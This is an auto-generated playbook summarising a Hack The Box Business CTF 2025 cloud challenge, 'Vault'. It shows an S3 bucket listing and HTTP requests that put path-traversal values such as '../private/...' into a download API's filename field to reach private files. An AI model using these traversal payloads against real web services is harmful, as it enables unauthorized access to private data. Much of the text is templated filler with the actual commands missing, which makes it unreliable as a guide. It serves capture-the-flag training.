# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-81C7983D712A2421`
> Repository: hackthebox/business-ctf-2025
> Original path: cloud/Vault/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/Vault/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Vault 4th 4 2025 Prepared By: busfactor Challenge Author: busfactor Difficulty: Very Easy Classification: Official

## Concept

Vault 4th 4 2025 Prepared By: busfactor Challenge Author: busfactor Difficulty: Very Easy Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic AWS S3 knowledge
- Basic web application knowledge
- Basic API testing

## Tools

file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

  volnaya-vault
  
  
  1000
  false
  
    vault/private/DIRECTORATE ALPHA & BETA FIELD OPERATIVES.docx
    2025-04-15T12:03:46.000Z
    "65b77ab8075e5be2b5b5ecc30d694c04"
    CRC32
    FULL_OBJECT
    8089
    
      f1c6d364f7991f7bdaf5a6f5860b1e4890c498b2d8646aa6036e58241a55b689
    
    STANDARD
  
...

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:

  AccessDenied
  Access Denied
  WKQAKR0Z6A24V841
  P5o8apU8XQ8VYSpps+YekXi9qo/RGEhpQR4KYcGnN8dIzxMqX3gM34vem3Rihoy2K2hleakOfkE=

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** POST /api/download HTTP/1.1
Host: volnaya-vault-lb-2115334219.eu-north-1.elb.amazonaws.com
Content-Length: 29
Content-Type: application/json

{"filename":"propaganda.png"}

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** POST /api/download HTTP/1.1
Host: volnaya-vault-lb-2115334219.eu-north-1.elb.amazonaws.com
Content-Length: 29
Content-Type: application/json

{"filename":"propaganda.png/../Vehicle_Log_Update_VZ-TRK-1138.txt"}

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** HTTP/1.1 200 OK
Date: Tue, 15 Apr 2025 12:17:46 GMT
Content-Type: application/json
Content-Length: 1655
Connection: keep-alive
Server: gunicorn

{
    "url": "https://volnaya-vault.s3.eu-north-1.amazonaws.com/vault/public/Vehicle_Log_Update_VZ-TRK-1138.txt?[SNIP]"
}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** POST /api/download HTTP/1.1
Host: volnaya-vault-lb-2115334219.eu-north-1.elb.amazonaws.com
Content-Length: 29
Content-Type: application/json

{"filename":"../private/_Post-Assessment Report.pdf"}

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `cloud/Vault/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/cloud/Vault/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
